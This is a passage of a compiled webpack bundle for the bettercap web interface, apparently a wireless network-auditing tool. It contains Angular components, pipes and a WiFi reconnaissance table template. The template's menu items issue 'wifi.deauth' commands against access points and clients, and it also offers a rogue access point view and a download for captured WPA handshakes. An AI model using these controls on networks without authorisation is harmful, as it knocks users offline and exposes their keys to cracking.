module.exports = ".signal-indicator--wrapper {\n  width: 30px;\n  display: table-cell;\n}\n.signal-indicator--wrapper:after {\n  content: \"\";\n  display: table;\n  clear: both;\n}\n.signal-indicator--wrapper .signal-indicator--step {\n  display: inline-block;\n  background-color: #32383e;\n  width: 5px;\n  transition: height 0.2s ease-in-out;\n  margin-right: 3px;\n  margin-bottom: 4px;\n  vertical-align: bottom;\n}\n.signal-indicator--wrapper .signal-indicator--step:last-child {\n  margin-right: 0;\n}\n.signal-indicator--wrapper .signal-indicator--step.signal-indicator__step1 {\n  height: 2px;\n}\n.signal-indicator--wrapper .signal-indicator--step.signal-indicator__step2 {\n  height: 5px;\n}\n.signal-indicator--wrapper .signal-indicator--step.signal-indicator__step3 {\n  height: 10px;\n}\n.signal-indicator--wrapper .signal-indicator--step.signal-indicator__step4 {\n  height: 15px;\n}\n.signal-indicator--wrapper.step__1 .currentStep {\n  background-color: red;\n}\n.signal-indicator--wrapper.step__2 .currentStep {\n  background-color: yellow;\n}\n.signal-indicator--wrapper.step__3 .currentStep {\n  background-color: yellowgreen;\n}\n.signal-indicator--wrapper.step__4 .currentStep {\n  background-color: green;\n}\n/*# sourceMappingURL=data:application/json;base64,eyJ2ZXJzaW9uIjozLCJzb3VyY2VzIjpbIi9ob21lL2V2aWxzb2NrZXQvTGFiL2JldHRlcmNhcC91aS9zcmMvYXBwL2NvbXBvbmVudHMvc2lnbmFsLWluZGljYXRvci9zaWduYWwtaW5kaWNhdG9yLmNvbXBvbmVudC5zY3NzIiwic3JjL2FwcC9jb21wb25lbnRzL3NpZ25hbC1pbmRpY2F0b3Ivc2lnbmFsLWluZGljYXRvci5jb21wb25lbnQuc2NzcyJdLCJuYW1lcyI6W10sIm1hcHBpbmdzIjoiQUFBQTtFQU1FLFdBQUE7RUFDQSxtQkFBQTtBQ0pGO0FERkU7RUFDRSxXQUFBO0VBQ0EsY0FBQTtFQUNBLFdBQUE7QUNJSjtBREFFO0VBQ0UscUJBQUE7RUFDQSx5QkFBQTtFQUNBLFVBQUE7RUFDQSxtQ0FBQTtFQUNBLGlCQUFBO0VBQ0Esa0JBQUE7RUFDQSxzQkFBQTtBQ0VKO0FEREk7RUFDRSxlQUFBO0FDR047QURESTtFQUNFLFdBQUE7QUNHTjtBRERJO0VBQ0UsV0FBQTtBQ0dOO0FEREk7RUFDRSxZQUFBO0FDR047QURESTtFQUNFLFlBQUE7QUNHTjtBRENJO0VBQ0UscUJBQUE7QUNDTjtBREdJO0VBQ0Usd0JBQUE7QUNETjtBREtJO0VBQ0UsNkJBQUE7QUNITjtBRE9JO0VBQ0UsdUJBQUE7QUNMTiIsImZpbGUiOiJzcmMvYXBwL2NvbXBvbmVudHMvc2lnbmFsLWluZGljYXRvci9zaWduYWwtaW5kaWNhdG9yLmNvbXBvbmVudC5zY3NzIiwic291cmNlc0NvbnRlbnQiOlsiLnNpZ25hbC1pbmRpY2F0b3ItLXdyYXBwZXIge1xuICAmOmFmdGVyIHtcbiAgICBjb250ZW50OiAnJztcbiAgICBkaXNwbGF5OnRhYmxlO1xuICAgIGNsZWFyOmJvdGg7XG4gIH1cbiAgd2lkdGg6MzBweDtcbiAgZGlzcGxheTp0YWJsZS1jZWxsO1xuICAuc2lnbmFsLWluZGljYXRvci0tc3RlcCB7XG4gICAgZGlzcGxheTppbmxpbmUtYmxvY2s7XG4gICAgYmFja2dyb3VuZC1jb2xvcjojMzIzODNlO1xuICAgIHdpZHRoOjVweDtcbiAgICB0cmFuc2l0aW9uOiBoZWlnaHQgLjJzIGVhc2UtaW4tb3V0O1xuICAgIG1hcmdpbi1yaWdodDozcHg7XG4gICAgbWFyZ2luLWJvdHRvbTogNHB4O1xuICAgIHZlcnRpY2FsLWFsaWduOiBib3R0b207XG4gICAgJjpsYXN0LWNoaWxkIHtcbiAgICAgIG1hcmdpbi1yaWdodDowO1xuICAgIH1cbiAgICAmLnNpZ25hbC1pbmRpY2F0b3JfX3N0ZXAxe1xuICAgICAgaGVpZ2h0OjJweDtcbiAgICB9XG4gICAgJi5zaWduYWwtaW5kaWNhdG9yX19zdGVwMntcbiAgICAgIGhlaWdodDo1cHg7XG4gICAgfVxuICAgICYuc2lnbmFsLWluZGljYXRvcl9fc3RlcDN7XG4gICAgICBoZWlnaHQ6MTBweDtcbiAgICB9XG4gICAgJi5zaWduYWwtaW5kaWNhdG9yX19zdGVwNHtcbiAgICAgIGhlaWdodDoxNXB4O1xuICAgIH1cbiAgfVxuICAmLnN0ZXBfXzF7XG4gICAgLmN1cnJlbnRTdGVwIHtcbiAgICAgIGJhY2tncm91bmQtY29sb3I6cmVkO1xuICAgIH1cbiAgfVxuICAmLnN0ZXBfXzJ7XG4gICAgLmN1cnJlbnRTdGVwIHtcbiAgICAgIGJhY2tncm91bmQtY29sb3I6eWVsbG93O1xuICAgIH1cbiAgfVxuICAmLnN0ZXBfXzN7XG4gICAgLmN1cnJlbnRTdGVwIHtcbiAgICAgIGJhY2tncm91bmQtY29sb3I6eWVsbG93Z3JlZW47XG4gICAgfVxuICB9XG4gICYuc3RlcF9fNHtcbiAgICAuY3VycmVudFN0ZXAge1xuICAgICAgYmFja2dyb3VuZC1jb2xvcjpncmVlbjtcbiAgICB9XG4gIH1cbn1cbiIsIi5zaWduYWwtaW5kaWNhdG9yLS13cmFwcGVyIHtcbiAgd2lkdGg6IDMwcHg7XG4gIGRpc3BsYXk6IHRhYmxlLWNlbGw7XG59XG4uc2lnbmFsLWluZGljYXRvci0td3JhcHBlcjphZnRlciB7XG4gIGNvbnRlbnQ6IFwiXCI7XG4gIGRpc3BsYXk6IHRhYmxlO1xuICBjbGVhcjogYm90aDtcbn1cbi5zaWduYWwtaW5kaWNhdG9yLS13cmFwcGVyIC5zaWduYWwtaW5kaWNhdG9yLS1zdGVwIHtcbiAgZGlzcGxheTogaW5saW5lLWJsb2NrO1xuICBiYWNrZ3JvdW5kLWNvbG9yOiAjMzIzODNlO1xuICB3aWR0aDogNXB4O1xuICB0cmFuc2l0aW9uOiBoZWlnaHQgMC4ycyBlYXNlLWluLW91dDtcbiAgbWFyZ2luLXJpZ2h0OiAzcHg7XG4gIG1hcmdpbi1ib3R0b206IDRweDtcbiAgdmVydGljYWwtYWxpZ246IGJvdHRvbTtcbn1cbi5zaWduYWwtaW5kaWNhdG9yLS13cmFwcGVyIC5zaWduYWwtaW5kaWNhdG9yLS1zdGVwOmxhc3QtY2hpbGQge1xuICBtYXJnaW4tcmlnaHQ6IDA7XG59XG4uc2lnbmFsLWluZGljYXRvci0td3JhcHBlciAuc2lnbmFsLWluZGljYXRvci0tc3RlcC5zaWduYWwtaW5kaWNhdG9yX19zdGVwMSB7XG4gIGhlaWdodDogMnB4O1xufVxuLnNpZ25hbC1pbmRpY2F0b3ItLXdyYXBwZXIgLnNpZ25hbC1pbmRpY2F0b3ItLXN0ZXAuc2lnbmFsLWluZGljYXRvcl9fc3RlcDIge1xuICBoZWlnaHQ6IDVweDtcbn1cbi5zaWduYWwtaW5kaWNhdG9yLS13cmFwcGVyIC5zaWduYWwtaW5kaWNhdG9yLS1zdGVwLnNpZ25hbC1pbmRpY2F0b3JfX3N0ZXAzIHtcbiAgaGVpZ2h0OiAxMHB4O1xufVxuLnNpZ25hbC1pbmRpY2F0b3ItLXdyYXBwZXIgLnNpZ25hbC1pbmRpY2F0b3ItLXN0ZXAuc2lnbmFsLWluZGljYXRvcl9fc3RlcDQge1xuICBoZWlnaHQ6IDE1cHg7XG59XG4uc2lnbmFsLWluZGljYXRvci0td3JhcHBlci5zdGVwX18xIC5jdXJyZW50U3RlcCB7XG4gIGJhY2tncm91bmQtY29sb3I6IHJlZDtcbn1cbi5zaWduYWwtaW5kaWNhdG9yLS13cmFwcGVyLnN0ZXBfXzIgLmN1cnJlbnRTdGVwIHtcbiAgYmFja2dyb3VuZC1jb2xvcjogeWVsbG93O1xufVxuLnNpZ25hbC1pbmRpY2F0b3ItLXdyYXBwZXIuc3RlcF9fMyAuY3VycmVudFN0ZXAge1xuICBiYWNrZ3JvdW5kLWNvbG9yOiB5ZWxsb3dncmVlbjtcbn1cbi5zaWduYWwtaW5kaWNhdG9yLS13cmFwcGVyLnN0ZXBfXzQgLmN1cnJlbnRTdGVwIHtcbiAgYmFja2dyb3VuZC1jb2xvcjogZ3JlZW47XG59Il19 */"

/***/ }),

/***/ "./src/app/components/signal-indicator/signal-indicator.component.ts":
/*!***************************************************************************!*\
  !*** ./src/app/components/signal-indicator/signal-indicator.component.ts ***!
  \***************************************************************************/
/*! exports provided: SignalIndicatorComponent */
/***/ (function(module, __webpack_exports__, __webpack_require__) {

"use strict";
__webpack_require__.r(__webpack_exports__);
/* harmony export (binding) */ __webpack_require__.d(__webpack_exports__, "SignalIndicatorComponent", function() { return SignalIndicatorComponent; });
/* harmony import */ var tslib__WEBPACK_IMPORTED_MODULE_0__ = __webpack_require__(/*! tslib */ "./node_modules/tslib/tslib.es6.js");
/* harmony import */ var _angular_core__WEBPACK_IMPORTED_MODULE_1__ = __webpack_require__(/*! @angular/core */ "./node_modules/@angular/core/fesm5/core.js");


var SignalIndicatorComponent = /** @class */ (function () {
    function SignalIndicatorComponent() {
        this.signal = 0;
    }
    SignalIndicatorComponent.prototype.ngOnChanges = function (changes) {
        if (changes.signalstrength) {
            this.signal = this._calculateStrength(changes.signalstrength.currentValue);
        }
    };
    // ref. https://www.metageek.com/training/resources/understanding-rssi-2.html
    SignalIndicatorComponent.prototype._calculateStrength = function (value) {
        if (value >= -67)
            return 4;
        else if (value >= -70)
            return 3;
        else if (value >= -80)
            return 2;
        else
            return 1;
    };
    tslib__WEBPACK_IMPORTED_MODULE_0__["__decorate"]([
        Object(_angular_core__WEBPACK_IMPORTED_MODULE_1__["Input"])(),
        tslib__WEBPACK_IMPORTED_MODULE_0__["__metadata"]("design:type", Number)
    ], SignalIndicatorComponent.prototype, "signalstrength", void 0);
    SignalIndicatorComponent = tslib__WEBPACK_IMPORTED_MODULE_0__["__decorate"]([
        Object(_angular_core__WEBPACK_IMPORTED_MODULE_1__["Component"])({
            selector: 'ui-signal-indicator',
            template: __webpack_require__(/*! ./signal-indicator.component.html */ "./src/app/components/signal-indicator/signal-indicator.component.html"),
            styles: [__webpack_require__(/*! ./signal-indicator.component.scss */ "./src/app/components/signal-indicator/signal-indicator.component.scss")]
        }),
        tslib__WEBPACK_IMPORTED_MODULE_0__["__metadata"]("design:paramtypes", [])
    ], SignalIndicatorComponent);
    return SignalIndicatorComponent;
}());



/***/ }),

/***/ "./src/app/components/size.pipe.ts":
/*!*****************************************!*\
  !*** ./src/app/components/size.pipe.ts ***!
  \*****************************************/
/*! exports provided: SizePipe */
/***/ (function(module, __webpack_exports__, __webpack_require__) {

"use strict";
__webpack_require__.r(__webpack_exports__);
/* harmony export (binding) */ __webpack_require__.d(__webpack_exports__, "SizePipe", function() { return SizePipe; });
/* harmony import */ var tslib__WEBPACK_IMPORTED_MODULE_0__ = __webpack_require__(/*! tslib */ "./node_modules/tslib/tslib.es6.js");
/* harmony import */ var _angular_core__WEBPACK_IMPORTED_MODULE_1__ = __webpack_require__(/*! @angular/core */ "./node_modules/@angular/core/fesm5/core.js");


var SizePipe = /** @class */ (function () {
    function SizePipe() {
        this.units = [
            'B',
            'KB',
            'MB',
            'GB',
            'TB',
            'PB'
        ];
    }
    SizePipe.prototype.transform = function (bytes, precision) {
        if (bytes === void 0) { bytes = 0; }
        if (precision === void 0) { precision = 2; }
        var sbytes = String(bytes);
        if (isNaN(parseFloat(sbytes)) || !isFinite(bytes))
            return sbytes;
        else if (bytes == 0)
            return '0';
        var unit = 0;
        while (bytes >= 1024) {
            bytes /= 1024;
            unit++;
        }
        return bytes.toFixed(+precision) + ' ' + this.units[unit];
    };
    SizePipe = tslib__WEBPACK_IMPORTED_MODULE_0__["__decorate"]([
        Object(_angular_core__WEBPACK_IMPORTED_MODULE_1__["Pipe"])({ name: 'size' })
    ], SizePipe);
    return SizePipe;
}());



/***/ }),

/***/ "./src/app/components/sortable-column/sortable-column.component.html":
/*!***************************************************************************!*\
  !*** ./src/app/components/sortable-column/sortable-column.component.html ***!
  \***************************************************************************/
/*! no static exports found */
/***/ (function(module, exports) {

module.exports = "<span style=\"cursor: pointer\" class=\"nowrap\">\n  <ng-content></ng-content>\n  <span style=\"margin-left:5px\">\n    <i class=\"fa fa-chevron-up\" *ngIf=\"sortDirection === 'desc'\" ></i>\n    <i class=\"fa fa-chevron-down\" *ngIf=\"sortDirection === 'asc'\"></i>\n  </span>\n</span>\n"

/***/ }),

/***/ "./src/app/components/sortable-column/sortable-column.component.ts":
/*!*************************************************************************!*\
  !*** ./src/app/components/sortable-column/sortable-column.component.ts ***!
  \*************************************************************************/
/*! exports provided: SortableColumnComponent */
/***/ (function(module, __webpack_exports__, __webpack_require__) {

"use strict";
__webpack_require__.r(__webpack_exports__);
/* harmony export (binding) */ __webpack_require__.d(__webpack_exports__, "SortableColumnComponent", function() { return SortableColumnComponent; });
/* harmony import */ var tslib__WEBPACK_IMPORTED_MODULE_0__ = __webpack_require__(/*! tslib */ "./node_modules/tslib/tslib.es6.js");
/* harmony import */ var _angular_core__WEBPACK_IMPORTED_MODULE_1__ = __webpack_require__(/*! @angular/core */ "./node_modules/@angular/core/fesm5/core.js");
/* harmony import */ var _services_sort_service__WEBPACK_IMPORTED_MODULE_2__ = __webpack_require__(/*! ../../services/sort.service */ "./src/app/services/sort.service.ts");



var SortableColumnComponent = /** @class */ (function () {
    function SortableColumnComponent(sortService) {
        this.sortService = sortService;
        this.sortDirection = '';
        this.sortType = '';
    }
    SortableColumnComponent.prototype.sort = function () {
        this.sortDirection = this.sortDirection === 'asc' ? 'desc' : 'asc';
        this.sortService.emitSort({
            field: this.columnName,
            direction: this.sortDirection,
            type: this.sortType,
        });
    };
    SortableColumnComponent.prototype.ngOnInit = function () {
        var _this = this;
        // subscribe to sort changes so we can react when other columns are sorted
        this.sortService.onSort.subscribe(function (event) {
            // reset this column's sort direction to hide the sort icons
            if (_this.columnName != event.field) {
                _this.sortDirection = '';
            }
        });
    };
    SortableColumnComponent.prototype.ngOnDestroy = function () {
    };
    tslib__WEBPACK_IMPORTED_MODULE_0__["__decorate"]([
        Object(_angular_core__WEBPACK_IMPORTED_MODULE_1__["Input"])('sortable-column'),
        tslib__WEBPACK_IMPORTED_MODULE_0__["__metadata"]("design:type", String)
    ], SortableColumnComponent.prototype, "columnName", void 0);
    tslib__WEBPACK_IMPORTED_MODULE_0__["__decorate"]([
        Object(_angular_core__WEBPACK_IMPORTED_MODULE_1__["Input"])('sort-direction'),
        tslib__WEBPACK_IMPORTED_MODULE_0__["__metadata"]("design:type", String)
    ], SortableColumnComponent.prototype, "sortDirection", void 0);
    tslib__WEBPACK_IMPORTED_MODULE_0__["__decorate"]([
        Object(_angular_core__WEBPACK_IMPORTED_MODULE_1__["Input"])('sort-type'),
        tslib__WEBPACK_IMPORTED_MODULE_0__["__metadata"]("design:type", String)
    ], SortableColumnComponent.prototype, "sortType", void 0);
    tslib__WEBPACK_IMPORTED_MODULE_0__["__decorate"]([
        Object(_angular_core__WEBPACK_IMPORTED_MODULE_1__["HostListener"])('click'),
        tslib__WEBPACK_IMPORTED_MODULE_0__["__metadata"]("design:type", Function),
        tslib__WEBPACK_IMPORTED_MODULE_0__["__metadata"]("design:paramtypes", []),
        tslib__WEBPACK_IMPORTED_MODULE_0__["__metadata"]("design:returntype", void 0)
    ], SortableColumnComponent.prototype, "sort", null);
    SortableColumnComponent = tslib__WEBPACK_IMPORTED_MODULE_0__["__decorate"]([
        Object(_angular_core__WEBPACK_IMPORTED_MODULE_1__["Component"])({
            selector: '[sortable-column]',
            template: __webpack_require__(/*! ./sortable-column.component.html */ "./src/app/components/sortable-column/sortable-column.component.html")
        }),
        tslib__WEBPACK_IMPORTED_MODULE_0__["__metadata"]("design:paramtypes", [_services_sort_service__WEBPACK_IMPORTED_MODULE_2__["SortService"]])
    ], SortableColumnComponent);
    return SortableColumnComponent;
}());



/***/ }),

/***/ "./src/app/components/unbash.pipe.ts":
/*!*******************************************!*\
  !*** ./src/app/components/unbash.pipe.ts ***!
  \*******************************************/
/*! exports provided: UnbashPipe */
/***/ (function(module, __webpack_exports__, __webpack_require__) {

"use strict";
__webpack_require__.r(__webpack_exports__);
/* harmony export (binding) */ __webpack_require__.d(__webpack_exports__, "UnbashPipe", function() { return UnbashPipe; });
/* harmony import */ var tslib__WEBPACK_IMPORTED_MODULE_0__ = __webpack_require__(/*! tslib */ "./node_modules/tslib/tslib.es6.js");
/* harmony import */ var _angular_core__WEBPACK_IMPORTED_MODULE_1__ = __webpack_require__(/*! @angular/core */ "./node_modules/@angular/core/fesm5/core.js");


var UnbashPipe = /** @class */ (function () {
    function UnbashPipe() {
    }
    // https://stackoverflow.com/questions/25245716/remove-all-ansi-colors-styles-from-strings
    UnbashPipe.prototype.transform = function (data) {
        return String(data).replace(/[\u001b\u009b][[()#;?]*(?:[0-9]{1,4}(?:;[0-9]{0,4})*)?[0-9A-ORZcf-nqry=><]/g, '');
    };
    UnbashPipe = tslib__WEBPACK_IMPORTED_MODULE_0__["__decorate"]([
        Object(_angular_core__WEBPACK_IMPORTED_MODULE_1__["Pipe"])({ name: 'unbash' })
    ], UnbashPipe);
    return UnbashPipe;
}());



/***/ }),

/***/ "./src/app/components/wifi-table/wifi-table.component.html":
/*!*****************************************************************!*\
  !*** ./src/app/components/wifi-table/wifi-table.component.html ***!
  \*****************************************************************/
/*! no static exports found */
/***/ (function(module, exports) {

module.exports = "<div class=\"wifi-view-tabs mb-2\">\n  <button type=\"button\" class=\"btn btn-sm\" [ngClass]=\"view == 'recon' ? 'btn-dark' : 'btn-outline-secondary'\"\n    (click)=\"view = 'recon'\">\n    <i class=\"fas fa-wifi\"></i> Recon\n  </button>\n  <button type=\"button\" class=\"btn btn-sm ml-1\" [ngClass]=\"view == 'rogue' ? 'btn-dark' : 'btn-outline-secondary'\"\n    (click)=\"view = 'rogue'\">\n    <i class=\"fas fa-broadcast-tower\"></i> Rogue AP\n    <span *ngIf=\"rogue && rogue.running\" class=\"badge badge-success ml-1\">running</span>\n    <span *ngIf=\"rogue && rogue.running && rogueClients > 0\" class=\"badge badge-danger ml-1\">{{ rogueClients }} clients</span>\n  </button>\n</div>\n\n<div *ngIf=\"view == 'recon'\" class=\"table-responsive\">\n  <table class=\"table table-dark table-sm\">\n    <thead>\n      <tr>\n        <th width=\"1%\" sortable-column=\"rssi\" sort-direction=\"asc\">RSSI</th>\n        <th sortable-column=\"mac\">BSSID</th>\n        <th sortable-column=\"hostname\">ESSID</th>\n        <th sortable-column=\"vendor\">Vendor</th>\n        <th sortable-column=\"encryption\" style=\"text-align:center\">Encryption</th>\n\n        <th width=\"1%\" *ngIf=\"hopping\" sortable-column=\"channel\">Ch</th>\n        <th width=\"1%\" *ngIf=\"!hopping\">\n          <button type=\"button\" class=\"btn btn-dark btn-sm\" (click)=\"api.cmd('wifi.recon.channel clear')\"\n            placement=\"right\" ngbTooltip=\"Restore channel hopping.\">\n            <i class=\"fas fa-broadcast-tower\"></i>\n          </button>\n        </th>\n\n        <th width=\"1%\" sortable-column=\"clients\">Clients</th>\n        <th sortable-column=\"sent\">Sent</th>\n        <th sortable-column=\"received\">Recvd</th>\n        <th sortable-column=\"last_seen\">Seen</th>\n      </tr>\n    </thead>\n    <tbody>\n\n      <tr *ngIf=\"aps && aps.length == 0\">\n        <td colspan=\"11\" align=\"center\">\n          <i>empty</i>\n        </td>\n      </tr>\n\n      <ng-container *ngFor=\"let ap of aps | search: omnibar.query\">\n        <tr\n          *ngIf=\"(!currAP || currAP.mac == ap.mac) && (!wifi || !wifi.state.channels.length || wifi.state.channels.includes(ap.channel))\"\n          [class.alive]=\"ap | alive:1000\">\n          <td>\n            <ui-signal-indicator [signalstrength]=\"ap.rssi\"></ui-signal-indicator>\n          </td>\n          <td>\n            <div ngbDropdown [open]=\"visibleMenu == ap.mac\">\n              <button class=\"btn btn-sm btn-dark btn-action\" ngbDropdownToggle\n                (click)=\"visibleMenu = (visibleMenu == ap.mac ? null : ap.mac)\">\n                {{ ap.mac | uppercase }}\n              </button>\n              <div ngbDropdownMenu class=\"menu-dropdown\">\n                <ul>\n                  <li>\n                    <a (click)=\"visibleMenu = null; clipboard.copy(ap.mac.toUpperCase())\">Copy</a>\n                  </li>\n                  <li>\n                    <a (click)=\"api.cmd('wifi.assoc ' + ap.mac); visibleMenu = null;\">Associate</a>\n                  </li>\n                  <li *ngIf=\"ap.clients.length > 0\">\n                    <a (click)=\"api.cmd('wifi.deauth ' + ap.mac); visibleMenu = null;\">Deauthenticate Clients</a>\n                  </li>\n                  <li>\n                    <a (click)=\"setAlias(ap); visibleMenu = null;\">Set Alias</a>\n                  </li>\n                </ul>\n              </div>\n            </div>\n          </td>\n\n          <td [class.empty]=\"ap.hostname === '<hidden>'\">\n            {{ ap.hostname }}\n            <span *ngIf=\"ap.alias\" class=\"badge badge-pill badge-secondary\" style=\"margin-left:5px\">{{ ap.alias\n              }}</span>\n          </td>\n\n          <td [class.empty]=\"!ap.vendor\">\n            {{ ap.vendor ? ap.vendor : 'unknown' }}\n          </td>\n\n          <td align=\"center\" class=\"nowrap\">\n            <i *ngIf=\"ap.encryption === 'OPEN'\" class=\"fas fa-unlock empty\" placement=\"top\"\n              ngbTooltip=\"Open Network\"></i>\n\n            <span>\n              <span style=\"cursor:pointer;\" *ngIf=\"ap.handshake\" (click)=\"downloadHandshakeFor(ap)\">\n                <i style=\" color: red; margin-right: 5px\"\n                  ngbTooltip=\"WPA key material captured to {{ handshakeFileFor(ap) }}\" class=\"fas fa-key\">\n                </i>\n              </span>\n              <span *ngIf=\"ap.encryption !== 'OPEN'\" ngbTooltip=\"{{ ap.cipher }}, {{ ap.authentication}}\">\n                {{ ap.encryption }}\n              </span>\n            </span>\n\n            <div ngbDropdown *ngIf=\"(ap.wps | json) != '{}'\" [open]=\"visibleWPS == ap.mac\" placement=\"left\"\n              style=\"display: inline\">\n              <button ngbDropdownToggle class=\"btn btn-sm badge badge-secondary btn-action drop-small btn-tiny\"\n                (click)=\"visibleWPS = (visibleWPS == ap.mac ? null : ap.mac)\">\n                WPS\n              </button>\n\n              <div ngbDropdownMenu class=\"menu-dropdown\">\n                <table class=\"table table-sm table-dark\">\n                  <tbody>\n                    <tr *ngFor=\"let item of ap.wps | keyvalue\">\n                      <th>{{ item.key }}</th>\n                      <td>{{ item.value }}</td>\n                    </tr>\n                  </tbody>\n                </table>\n              </div>\n            </div>\n\n          </td>\n\n          <td *ngIf=\"hopping\" align=\"center\">\n            <button type=\"button\" class=\"btn btn-dark btn-sm btn-action\"\n              (click)=\"api.cmd('wifi.recon.channel ' + ap.channel)\" ngbTooltip=\"Stay on channel {{ ap.channel }}.\">\n              {{ ap.channel }}\n            </button>\n          </td>\n          <td *ngIf=\"!hopping\" align=\"center\">\n            {{ ap.channel }}\n          </td>\n\n          <td [class.empty]=\"ap.clients.length == 0\" align=\"center\">\n            <span *ngIf=\"ap.clients.length == 0\">0</span>\n            <span *ngIf=\"ap.clients.length > 0\">\n              <span style=\"cursor:pointer;\" class=\"badge badge-danger\" (click)=\"currAP = (currAP ? null : ap)\">\n                {{ ap.clients.length }}\n                <i *ngIf=\"!currAP\" class=\"fas fa-angle-right\"></i>\n                <i *ngIf=\"currAP && currAP.mac == ap.mac\" class=\"fas fa-angle-down\"></i>\n              </span>\n            </span>\n          </td>\n\n          <td [class.empty]=\"!ap.sent\">{{ ap.sent | size }}</td>\n          <td [class.empty]=\"!ap.received\">{{ ap.received | size }}</td>\n          <td class=\"time\">{{ ap.last_seen | date: 'HH:mm:ss' }}</td>\n\n        </tr>\n      </ng-container>\n    </tbody>\n  </table>\n\n  <table *ngIf=\"currAP\" class=\"table table-sm table-dark\">\n    <thead>\n      <tr>\n        <th style=\"width:1%\">RSSI</th>\n        <th style=\"width:1%\">MAC</th>\n        <th>Vendor</th>\n        <th>Sent</th>\n        <th>Recvd</th>\n        <th style=\"width:1%\" class=\"nowrap\">First Seen</th>\n        <th style=\"width:1%\" class=\"nowrap\">Last Seen</th>\n      </tr>\n    </thead>\n    <tbody>\n      <tr *ngIf=\"currAP.clients.length == 0\">\n        <td colspan=\"2\" align=\"center\">\n          <i>empty</i>\n        </td>\n      </tr>\n\n      <tr *ngFor=\"let client of currAP.clients | search: omnibar.query\">\n        <td>\n          <ui-signal-indicator [signalstrength]=\"client.rssi\"></ui-signal-indicator>\n        </td>\n        <td class=\"nowrap\">\n          <span ngbDropdown [open]=\"visibleClientMenu == client.mac\">\n            <button class=\"btn btn-sm btn-dark btn-action\" ngbDropdownToggle\n              (click)=\"visibleClientMenu = (visibleClientMenu == client.mac ? null : client.mac)\">\n              {{ client.mac | uppercase }}\n            </button>\n            <div ngbDropdownMenu class=\"menu-dropdown\">\n              <ul>\n                <li>\n                  <a (click)=\"visibleMenu = null; clipboard.copy(client.mac.toUpperCase())\">Copy</a>\n                </li>\n                <li>\n                  <a (click)=\"setAlias(client); visibleClientMenu = null;\">Set Alias</a>\n                </li>\n                <li>\n                  <a (click)=\"api.cmd('wifi.deauth ' + client.mac); visibleClientMenu = null;\">Deauthenticate</a>\n                </li>\n              </ul>\n            </div>\n          </span>\n\n          <span *ngIf=\"client.alias\" (click)=\"setAlias(client)\" class=\"badge badge-pill badge-secondary\"\n            style=\"margin-left: 5px; cursor:pointer\">\n            {{ client.alias }}\n          </span>\n        </td>\n        <td [class.empty]=\"!client.vendor\">\n          {{ client.vendor ? client.vendor : 'unknown' }}\n        </td>\n        <td class=\"nowrap\" [class.empty]=\"!client.sent\">{{ client.sent | size }}</td>\n        <td class=\"nowrap\" [class.empty]=\"!client.received\">{{ client.received | size }}</td>\n        <td>\n          {{ client.first_seen | date: 'HH:mm:ss' }}\n        </td>\n        <td>\n          {{ client.last_seen | date: 'HH:mm:ss' }}\n        </td>\n      </tr>\n    </tbody>\n  </table>\n</div>\n\n<ui-rogue-ap [style.display]=\"view == 'rogue' ? 'block' : 'none'\"></ui-rogue-ap>\n\n<div id=\"inputModal\" class=\"modal fade\" tabindex=\"-1\" role=\"dialog\" aria-labelledby=\"inputModalTitle\">\n  <div class=\"modal-dialog\" role=\"document\">\n    <div class=\"modal-content\">\n      <div class=\"modal-header\">\n        <div class=\"modal-title\">\n          <h5 id=\"inputModalTitle\"></h5>\n        </div>\n        <button type=\"button\" class=\"close\" data-dismiss=\"modal\" aria-label=\"Close\">\n          <span aria-hidden=\"true\">&times;</span>\n        </button>\n      </div>\n      <div class=\"modal-body\">\n        <form (ngSubmit)=\"doSetAlias()\">\n          <div class=\"form-group row\">\n            <div class=\"col\">\n              <input type=\"text\" class=\"form-control param-input\" id=\"in\" value=\"\">\n              <input type=\"hidden\" id=\"inhost\" value=\"\">\n            </div>\n          </div>\n          <div class=\"text-right\">\n            <button type=\"submit\" class=\"btn btn-dark\">Ok</button>\n          </div>\n        </form>\n      </div>\n    </div>\n  </div>\n</div>"

/***/ }),

/***/ "./src/app/components/wifi-table/wifi-table.component.scss":
/*!*****************************************************************!*\
  !*** ./src/app/components/wifi-table/wifi-table.component.scss ***!
  \*****************************************************************/
/*! no static exports found */
/***/ (function(module, exports) {

module.exports = ".wifi-view-tabs {\n  display: flex;\n  align-items: center;\n  gap: 6px;\n  margin-bottom: 10px;\n}\n.wifi-view-tabs .btn {\n  font-size: 0.8rem;\n  padding: 0.2rem 0.55rem;\n  border-radius: 3px;\n}\n.wifi-view-tabs .badge {\n  font-size: 0.65rem;\n  margin-left: 3px;\n}\n/*# sourceMappingURL=data:application/json;base64,eyJ2ZXJzaW9uIjozLCJzb3VyY2VzIjpbIi9ob21lL2V2aWxzb2NrZXQvTGFiL2JldHRlcmNhcC91aS9zcmMvYXBwL2NvbXBvbmVudHMvd2lmaS10YWJsZS93aWZpLXRhYmxlLmNvbXBvbmVudC5zY3NzIiwic3JjL2FwcC9jb21wb25lbnRzL3dpZmktdGFibGUvd2lmaS10YWJsZS5jb21wb25lbnQuc2NzcyJdLCJuYW1lcyI6W10sIm1hcHBpbmdzIjoiQUFBQTtFQUNJLGFBQUE7RUFDQSxtQkFBQTtFQUNBLFFBQUE7RUFDQSxtQkFBQTtBQ0NKO0FEQ0k7RUFDSSxpQkFBQTtFQUNBLHVCQUFBO0VBQ0Esa0JBQUE7QUNDUjtBREVJO0VBQ0ksa0JBQUE7RUFDQSxnQkFBQTtBQ0FSIiwiZmlsZSI6InNyYy9hcHAvY29tcG9uZW50cy93aWZpLXRhYmxlL3dpZmktdGFibGUuY29tcG9uZW50LnNjc3MiLCJzb3VyY2VzQ29udGVudCI6WyIud2lmaS12aWV3LXRhYnMge1xuICAgIGRpc3BsYXk6IGZsZXg7XG4gICAgYWxpZ24taXRlbXM6IGNlbnRlcjtcbiAgICBnYXA6IDZweDtcbiAgICBtYXJnaW4tYm90dG9tOiAxMHB4O1xuXG4gICAgLmJ0biB7XG4gICAgICAgIGZvbnQtc2l6ZTogLjhyZW07XG4gICAgICAgIHBhZGRpbmc6IC4ycmVtIC41NXJlbTtcbiAgICAgICAgYm9yZGVyLXJhZGl1czogM3B4O1xuICAgIH1cblxuICAgIC5iYWRnZSB7XG4gICAgICAgIGZvbnQtc2l6ZTogLjY1cmVtO1xuICAgICAgICBtYXJnaW4tbGVmdDogM3B4O1xuICAgIH1cbn1cbiIsIi53aWZpLXZpZXctdGFicyB7XG4gIGRpc3BsYXk6IGZsZXg7XG4gIGFsaWduLWl0ZW1zOiBjZW50ZXI7XG4gIGdhcDogNnB4O1xuICBtYXJnaW4tYm90dG9tOiAxMHB4O1xufVxuLndpZmktdmlldy10YWJzIC5idG4ge1xu